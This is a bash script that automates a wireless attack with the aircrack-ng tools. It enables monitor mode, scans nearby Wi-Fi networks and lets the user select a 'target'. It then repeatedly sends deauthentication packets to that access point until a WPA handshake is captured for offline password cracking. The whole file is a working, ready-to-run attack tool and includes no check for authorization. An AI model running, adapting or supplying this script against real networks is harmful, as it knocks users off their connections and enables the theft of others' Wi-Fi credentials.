#!/usr/bin/env bash
# Wi-Fi Handshake Capture Automation Script
# Updated for portability, safety, and robustness

set -euo pipefail

# ---------- CONFIGURATION ----------
HANDSHAKE_TIMEOUT=300   # seconds to wait before giving up
COUNTDOWN_DELAY=0.3     # countdown step delay
# -----------------------------------

# Cleanup temp files on exit
trap 'rm -f iwconfig_output.txt iwconfigMon_output.txt tempDetails.txt airodump_ChannelnMac.txt GimmeAHandshake.txt iwconfig2_output.txt' EXIT

# Helper: Countdown function
countdown() {
    for sec in "$@"; do
        echo -n "$sec"
        for _ in {1..3}; do
            echo -n "."
            sleep "$COUNTDOWN_DELAY"
        done
        echo
    done
}

# Step 0 - Detect Wireless Interface
iface=$(iw dev | awk '$1=="Interface"{print $2}' | head -n 1)
if [[ -z "$iface" ]]; then
    echo "No wireless interface detected. Please connect a Wi-Fi adapter."
    exit 1
fi

# 1 - Check Wireless NIC
iwconfig > iwconfig_output.txt
if grep -q "$iface" iwconfig_output.txt; then
    echo "Wireless adapter '$iface' found"
else
    echo "No Wireless NIC Detected. Re-insert."
    countdown 3 2 1
    echo "Goodbye :)"
    exit 1
fi

echo "##############################################"

# 2 - Kill Unwanted Processes
sudo airmon-ng check kill

echo "##############################################"

# 3 - Enable Monitor Mode
sudo airmon-ng start "$iface"

# Verify monitor mode
mon_iface=$(iw dev | awk '$1=="Interface"{print $2}' | grep mon || true)
if [[ -z "$mon_iface" ]]; then
    echo "Failed to enable monitor mode."
    countdown 3 2 1
    exit 1
fi
echo "Interface '$mon_iface' is now in MONITOR mode"

echo "##############################################"

# 4 - Scan for networks
read -rp "How many seconds do you want to scan for? " scan_time
echo "Press Ctrl+C after $scan_time seconds to stop scanning."

sudo timeout "$scan_time" airodump-ng "$mon_iface" --output-format csv -w airodump_scan
csv_file="airodump_scan-01.csv"

if [[ ! -f "$csv_file" ]]; then
    echo "No scan results found."
    exit 1
fi

# Extract network list
awk -F',' 'NR>2 && $1!="" && $4!="Station MAC"{print NR-2 "\t" $1 "\t" $6 "\t" $4 "\t" $14}' "$csv_file" > tempDetails.txt
echo "Available networks:"
cat tempDetails.txt

read -rp "Enter the number of the Wi-Fi network to target: " wifi_num
target_line=$(grep -P "^$wifi_num\t" tempDetails.txt || true)

if [[ -z "$target_line" ]]; then
    echo "Invalid selection."
    exit 1
fi

# Extract target info
IFS=$'\t' read -r _ hold_BSSID hold_CH _ hold_ESSID <<< "$target_line"
echo "Selected network: $hold_ESSID ($hold_BSSID) on channel $hold_CH"

# 5 - Handshake capture
read -rp "Enter file name for the handshake capture: " file_pcap
touch GimmeAHandshake.txt

echo "Starting handshake capture (timeout: ${HANDSHAKE_TIMEOUT}s)..."
start_time=$(date +%s)
while true; do
    # Capture packets
    sudo timeout 5 airodump-ng -w "$file_pcap" -c "$hold_CH" --bssid "$hold_BSSID" "$mon_iface" > GimmeAHandshake.txt 2>&1 || true
    
    # Send deauth
    sudo aireplay-ng --deauth 10 -a "$hold_BSSID" "$mon_iface" || true
    
    # Check handshake
    if grep -q "WPA handshake: $hold_BSSID" GimmeAHandshake.txt; then
        echo "Handshake captured successfully!"
        break
    fi
    
    # Timeout check
    now=$(date +%s)
    if (( now - start_time > HANDSHAKE_TIMEOUT )); then
        echo "Timeout: No handshake detected."
        break
    fi
done

# 6 - Restore interface
echo "Restoring interface state..."
sudo airmon-ng stop "$mon_iface"

iwconfig > iwconfig2_output.txt
if grep -q "$iface" iwconfig2_output.txt; then
    echo "Interface '$iface' restored to managed mode."
else
    echo "Warning: Interface state not restored. Try: sudo airmon-ng stop $mon_iface"
fi

echo "########## TERMINATED ##########"

